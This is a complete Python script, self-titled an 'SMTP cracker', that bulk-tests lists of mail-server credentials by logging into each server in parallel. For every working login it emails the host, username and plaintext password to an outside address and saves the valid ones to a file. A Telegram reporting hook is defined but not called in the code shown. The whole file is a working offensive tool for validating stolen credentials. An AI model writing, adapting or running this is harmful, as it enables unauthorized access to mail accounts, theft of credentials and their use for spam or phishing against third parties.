import smtplib
import datetime
import os
import argparse
import multiprocessing
from email.mime.text import MIMEText
from email.mime.multipart import MIMEMultipart
from dotenv import load_dotenv
from colorama import Fore, Style, init
import requests
import concurrent.futures
from tqdm import tqdm
import time
import sys

# Initialize Colorama
init(autoreset=True)

# Load .env
load_dotenv()

# Colors
RED = Fore.RED
GREEN = Fore.GREEN
BLUE = Fore.BLUE
MAGENTA = Fore.MAGENTA
YELLOW = Fore.YELLOW
CYAN = Fore.CYAN
RESET = Style.RESET_ALL

# Config
BOT_TOKEN = os.getenv('BOT_TOKEN')
CHAT_ID = os.getenv('CHAT_ID')
USER_EMAIL = os.getenv('USER_EMAIL')
OUTPUT_DIR = os.getenv('OUTPUT_DIR', 'SMTP_RESULTS')
JOBS_DIR = os.getenv('JOBS_DIR', 'jobs')
ENABLE_TELEGRAM = str(os.getenv('ENABLE_TELEGRAM')).capitalize() == 'True'
SMTP_DATA_SEPARATOR = os.getenv('SMTP_DATA_SEPARATOR') or '|'

os.makedirs(OUTPUT_DIR, exist_ok=True)
os.makedirs(JOBS_DIR, exist_ok=True)

CHECKPOINT_FILE = '.smtp_checkpoint.txt'

def banner():
    print(
f'''{GREEN}
██████   █████  ██████  ██    ██ ██████   █████  ███    ██ ██████   █████  
██   ██ ██   ██ ██   ██  ██  ██  ██   ██ ██   ██ ████   ██ ██   ██ ██   ██ 
██████  ███████ ██████    ████   ██████  ███████ ██ ██  ██ ██   ██ ███████ 
██   ██ ██   ██ ██   ██    ██    ██      ██   ██ ██  ██ ██ ██   ██ ██   ██ 
██████  ██   ██ ██████     ██    ██      ██   ██ ██   ████ ██████  ██   ██

{RED}[{YELLOW}#{RED}]{YELLOW} Version:{MAGENTA} 4.2
{RESET}'''
    )

def send_telegram_message(bot_token, chat_id, message_text):
    try:
        requests.post(f'https://api.telegram.org/bot{bot_token}/sendMessage',
                      data={'chat_id': chat_id, 'text': message_text}, timeout=10)
    except:
        pass

def remove_duplicates(smtp_list):
    return list(dict.fromkeys(smtp_list))

def load_checkpoint():
    if os.path.exists(CHECKPOINT_FILE):
        try:
            with open(CHECKPOINT_FILE, 'r') as f:
                return int(f.read().strip())
        except:
            return 0
    return 0

def save_checkpoint(count):
    try:
        with open(CHECKPOINT_FILE, 'w') as f:
            f.write(str(count))
    except:
        pass

def check_smtp(task, counter, lock):
    """Worker function - minimal output"""
    smtp_data, receiver_email, check_count, output_filename = task
    server = "unknown"
    try:
        parts = [x.strip() for x in smtp_data.split(SMTP_DATA_SEPARATOR)]
        server, port, username, password = parts[:4]

        message = MIMEMultipart()
        message['From'] = username
        message['To'] = receiver_email
        message['Subject'] = 'Test Email'
        body = f"""SMTP is working!\nHost: {server}\nPort: {port}\nUser: {username}\nPass: {password}\n\nAUTHOR: Nyx"""
        message.attach(MIMEText(body, 'plain'))

        with smtplib.SMTP(server, int(port), timeout=15) as smtp:
            smtp.starttls()
            smtp.login(username, password)
            smtp.sendmail(username, receiver_email, message.as_string())

        good_smtp = f"{server}|{port}|{username}|{password}"
        with lock:
            with open(output_filename, 'a+', encoding='utf-8') as f:
                f.write(good_smtp + '\n')
            counter['valid'] += 1
            counter['last_success'] = f"{server}"

    except Exception as e:
        with lock:
            counter['failed'] += 1
            counter['last_fail'] = f"{server}"

def process_smtp_file(smtp_file, email_to_check, max_processes, output_filename):
    with open(smtp_file, 'r', encoding='utf-8', errors='ignore') as f:
        smtp_details = f.readlines()

    unique_smtp = remove_duplicates([line.strip() for line in smtp_details if line.strip()])
    duplicates = len(smtp_details) - len(unique_smtp)

    print(f"{CYAN}[+] Loaded file: {os.path.basename(smtp_file)}{RESET}")
    print(f"{CYAN}[+] Total SMTP: {len(unique_smtp)} | Duplicates removed: {duplicates}{RESET}\n")

    start_idx = load_checkpoint()
    if start_idx >= len(unique_smtp):
        print(f"{GREEN}[+] File already completed.{RESET}")
        return

    tasks = [(unique_smtp[i], email_to_check, i+1, output_filename) for i in range(start_idx, len(unique_smtp))]

    manager = multiprocessing.Manager()
    counter = manager.dict({'valid': 0, 'failed': 0, 'last_success': '', 'last_fail': ''})
    lock = manager.Lock()

    print(f"{YELLOW}[*] Launching {max_processes} processes...\n{RESET}")

    with tqdm(total=len(tasks), desc="Cracking SMTP", ncols=100, colour='green', unit="smtp") as pbar:
        with concurrent.futures.ProcessPoolExecutor(max_workers=max_processes) as executor:
            future_to_task = {executor.submit(check_smtp, task, counter, lock): task for task in tasks}

            for future in concurrent.futures.as_completed(future_to_task):
                pbar.update(1)
                current = pbar.n
                save_checkpoint(start_idx + current)

                # Live stats on same line
                valid = counter['valid']
                failed = counter['failed']
                last = counter.get('last_success') or counter.get('last_fail') or ''
                status = f"{GREEN}✓{RESET}" if counter.get('last_success') else f"{RED}✗{RESET}"

                line = f"\r{GREEN}Valid: {valid} | {RED}Failed: {failed} | {YELLOW}Progress: {current}/{len(tasks)} {status} {last[:40]}{RESET}"
                sys.stdout.write(line)
                sys.stdout.flush()

    print(f"\n\n{GREEN}═"*80)
    print(f"{GREEN}[+] FINAL STATS → Total: {len(tasks)} | Valid: {counter['valid']} | Failed: {counter['failed']}{RESET}")
    print(f"{GREEN}═"*80 + "\n")

def main():
    parser = argparse.ArgumentParser(description="NYX SMTP CRACKER v4.2")
    parser.add_argument('--smtp-file', type=str, help="Single SMTP file")
    parser.add_argument('--dir-check', type=str, default=JOBS_DIR, help="Directory with SMTP files")
    parser.add_argument('--email', type=str, default=USER_EMAIL, help="Test email")
    parser.add_argument('--processes', type=int, default=0, help="Processes (0 = auto)")

    args = parser.parse_args()
    now = datetime.datetime.now().strftime("%Y_%m_%d-%H_%M_%S")

    if args.processes <= 0:
        args.processes = multiprocessing.cpu_count() * 2

    if args.dir_check and not args.smtp_file:
        if not os.path.exists(args.dir_check):
            print(f"{RED}[!] Directory not found{RESET}")
            return
        smtp_files = [f for f in os.listdir(args.dir_check) if f.endswith('.txt')]
        if not smtp_files:
            print(f"{RED}[!] No .txt files found{RESET}")
            return

        for smtp_file in smtp_files:
            full_path = os.path.join(args.dir_check, smtp_file)
            output_filename = f"{OUTPUT_DIR}/{now}_{smtp_file}"
            process_smtp_file(full_path, args.email, args.processes, output_filename)

    elif args.smtp_file:
        output_filename = f"{OUTPUT_DIR}/{now}_{os.path.basename(args.smtp_file)}"
        process_smtp_file(args.smtp_file, args.email, args.processes, output_filename)
    else:
        print(f"{RED}[!] Use --smtp-file or --dir-check{RESET}")

if __name__ == "__main__":
    try:
        banner()
        main()
    except KeyboardInterrupt:
        print(f"\n\n{YELLOW}[!] Stopped by user{RESET}")
    except Exception as e:
        print(f"{RED}[!] Error: {e}{RESET}")